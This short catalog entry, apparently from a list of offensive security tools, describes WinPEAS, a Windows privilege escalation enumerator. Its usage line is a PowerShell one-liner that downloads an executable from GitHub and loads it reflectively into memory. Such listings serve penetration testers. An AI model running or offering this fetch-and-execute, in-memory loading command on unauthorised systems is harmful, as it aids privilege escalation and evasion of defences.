---
name: "WinPEAS"
url: "https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS"
tagline: "Windows privilege escalation"
order: 3
added: 2022-09-24
---

WinPEAS is a nice verbose privilege escalation for finding local privesc routes on Windows endpoints. 

**Install + Usage:** 

```bash
$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASany_ofs.exe" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")
```

![image](https://user-images.githubusercontent.com/100603074/192070193-fed8a0e8-b82a-4338-9209-6352f33ab6b8.png)
